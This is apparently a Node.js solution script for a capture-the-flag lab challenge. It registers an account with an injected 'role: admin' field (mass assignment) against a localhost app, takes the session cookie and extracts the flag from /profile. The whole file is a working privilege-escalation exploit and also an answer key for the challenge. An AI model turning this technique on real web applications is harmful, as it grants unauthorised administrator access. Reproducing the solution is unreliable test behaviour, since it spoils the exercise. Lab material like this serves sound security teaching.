#!/usr/bin/env node
// Challenge 6 - Self-Promotion: mass assignment of the role field at registration.
// Usage: node solutions/06-self-promotion.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const name = `mallory${Date.now() % 100000}`;
  const res = await fetch(`${BASE}/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: name, email: `${name}@evil.io`, password: 'secret1', role: 'admin' }),
    redirect: 'manual',
  });
  if (res.status !== 302) throw new Error(`registration failed with HTTP ${res.status}`);
  const cookie = res.headers.get('set-cookie').split(';')[0];

  const profile = await (await fetch(`${BASE}/profile`, { headers: { Cookie: cookie } })).text();
  const flag = profile.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found on /profile');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
